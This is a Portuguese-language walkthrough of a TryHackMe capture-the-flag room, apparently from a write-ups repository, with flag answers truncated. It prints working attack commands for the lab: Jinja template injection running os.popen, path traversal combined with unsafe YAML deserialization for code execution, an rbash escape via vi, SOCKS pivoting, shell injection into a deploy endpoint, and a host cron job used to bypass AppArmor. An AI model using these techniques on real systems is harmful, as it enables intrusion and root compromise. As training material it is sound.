# Side Quest 6 - The Matryoshka

Guia da sala [SQ6: The Matryoshka](https://tryhackme.com/room/sq6-the-matryoshka-h34s). A cadeia passa por um portal vulnerável, um pipeline de telemetria, um shell restrito, uma segunda rede de contêineres e uma tarefa do host. Use uma Kali conectada à VPN. A AttackBox não é necessária. As portas abaixo foram observadas na instância analisada; confirme-as na sua máquina.

```bash
export TARGET='IP_DA_LAB_MACHINE'
```

## Tarefa 1, pergunta 1 - Through the first wall

### Encontrar a primeira parede

A sala expõe muitos serviços falsos. O portal **Cypher Relay — Operator Portal** respondeu na porta `5723`. Teste o parâmetro `node` de `/status` com `{{7*7}}`: o retorno `49` demonstra que a entrada é interpretada por Jinja. A partir da injeção de template, leia `/app/flag.txt` no contêiner do portal e confira a primeira flag.

```bash
curl -G --data-urlencode 'node={{7*7}}' "http://${TARGET}:5723/status"
curl -G \
  --data-urlencode "node={{cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read()}}" \
  "http://${TARGET}:5723/status"
```

O valor de `/app/flag.txt` resolve a primeira pergunta.

Resposta: `THM{the...}`

## Tarefa 1, pergunta 2 - Feed the stream and see what it builds

O mesmo acesso ao portal permite ler `/etc/relay/pipeline.conf`. Ele aponta o FTP anônimo `dropbox:21`, o `collector`, que normaliza registros em `/ingest/normalized`, e o `builder`, que compila manifestos em `normalized/manifests`.

### Alimentar o pipeline

Na instância analisada, o FTP foi publicado na porta `7319`. O arquivo `sample-telemetry.log` mostra o formato `timestamp|source|message`. O coletor processa arquivos terminados em `.log` e cria recibos em `/processed`.

O campo `source` controla o destino do registro normalizado. Inspecione o caminho efetivo antes de construir o manifesto: uma travessia como `../../incoming/<marcador>` pode gravar um arquivo visível na raiz do FTP. A partir dela, ajuste `source` para colocar o conteúdo em `/ingest/normalized/manifests/<nome>.yml`. **Use `.yml`**: o `builder` observado procura essa extensão e ignora `.yaml`, `.json` e `.manifest`.

O construtor carrega YAML com `yaml.load(..., Loader=yaml.Loader)`. Uma tag `!!python/object/apply:os.system` em um manifesto válido permite executar um comando no contêiner do `builder`. Antes de procurar a flag, faça uma prova inofensiva, por exemplo, escrever o resultado de `id` em um arquivo de teste. Envie o registro ao FTP como `.part` e renomeie-o para `.log` após concluir a transferência, evitando leitura parcial.

```python
from ftplib import FTP
from io import BytesIO

ftp = FTP()
ftp.connect(TARGET, 7319)
ftp.login('anonymous', 'anonymous')
ftp.storbinary('STOR prova.part', BytesIO(registro.encode()))
ftp.rename('prova.part', 'prova.log')
ftp.quit()
```

O recibo aparecerá em `processed/prova.log.receipt`. Depois de confirmar a execução, procure a segunda flag em `/opt/build/flag.txt`. Para trazer o resultado à Kali, o comando executado no `builder` pode enviá-lo ao FTP interno `dropbox:21`, que também é legível pela porta externa.

Resposta: `THM{the...}`

## Tarefa 1, pergunta 3 - A shell that isn't a shell

### Sair do shell restrito

Em `/app/deploy/relay.env`, acessível pelo estágio anterior, está a configuração necessária para o login seguinte.

O SSH do contêiner `gate` estava publicado na porta `4117`. Use o usuário e a senha encontrados em `relay.env`. O login abre `/usr/local/bin/relay-shell`, que reduz o `PATH` e inicia `/bin/rbash`.

O editor `vi` está entre os comandos permitidos. Dentro dele, configure `/bin/sh` como shell e chame o programa SUID `relay-token`:

```text
:set shell=/bin/sh
:! /usr/local/bin/relay-token
```

O binário lê `/opt/gate/flag.txt` e revela a terceira flag. Examine seu comportamento antes de tentar usá-lo para outras etapas: ele serve para entregar essa flag, não para escapar ao host.

Resposta: `THM{a_s...}`

## Tarefa 1, pergunta 4 - Out of the box

### Alcançar a rede administrativa

O `gate` possui uma segunda interface na rede `172.20.0.0/16`, inacessível diretamente do portal. O SSH aceita encaminhamento; abra um proxy SOCKS na Kali:

```bash
ssh -N -D 127.0.0.1:10808 -p 4117 relay@"$TARGET"
```

Nessa rede, `orchestrator` foi encontrado em `172.20.0.2:8000`. O serviço de implantação aceita um passo de shell no corpo de `POST /deploy`. Confirme o contexto e examine a montagem `/host`:

```bash
curl --socks5-hostname 127.0.0.1:10808 \
  --data-raw 'id; ls -la /host' \
  http://172.20.0.2:8000/deploy
```

A quarta flag fica em `/host/root/host_root.flag`. Leia o arquivo pelo mesmo canal de implantação:

```bash
curl --socks5-hostname 127.0.0.1:10808 \
  --data-raw 'cat /host/root/host_root.flag' \
  http://172.20.0.2:8000/deploy
```

Resposta: `THM{the...}`

## Tarefa 1, pergunta 5 - Past the last wall

### A última parede

O processo de implantação tem UID 0 e monta o disco do host em `/host`, mas o perfil AppArmor `relay-deploy (enforce)` bloqueia a leitura de `/host/opt/relay/vault`. Confirme o perfil em `/proc/self/attr/current`.

Como a montagem do host é gravável, uma tarefa temporária em `/host/etc/cron.d` pode executar um script **pelo cron do host**, fora desse perfil. Antes de ler o cofre, faça o script registrar `id` e `/proc/self/attr/current`; o resultado esperado é `uid=0(root)` e `unconfined`. Então leia `/opt/relay/vault/flag.txt` para um arquivo de resultado acessível por `/host`. Remova a tarefa, o script e o resultado após obter a quinta flag.

Resposta: `THM{roo...}`

## Tarefa 1, pergunta 6 - The one service standing all alone

### Serviço isolado

A sexta flag é independente dessa cadeia. Entre as portas que imitam Redis, a `2341` se diferenciou pelas chaves `cypher:note` e `cypher:side_flag`:

```bash
redis-cli -h "$TARGET" -p 2341 KEYS '*'
redis-cli -h "$TARGET" -p 2341 GET cypher:side_flag
```

O valor retornado por `GET cypher:side_flag` resolve a última pergunta.

Resposta: `THM{not...}`

## Conferência

As seis perguntas seguem, nessa ordem, as etapas: portal, builder, shell restrito, host, cofre e Redis. Registre as flags obtidas de cada arquivo e serviço na sala. Este guia omite as respostas completas para preservar o exercício.

## Arquivos auxiliares

Os comandos de shell e o trecho Python de envio ao FTP estão no próprio guia. Esta missão não usa arquivos auxiliares publicados na pasta `scripts/`.

[Voltar às Side Quests de 2026](README.md)
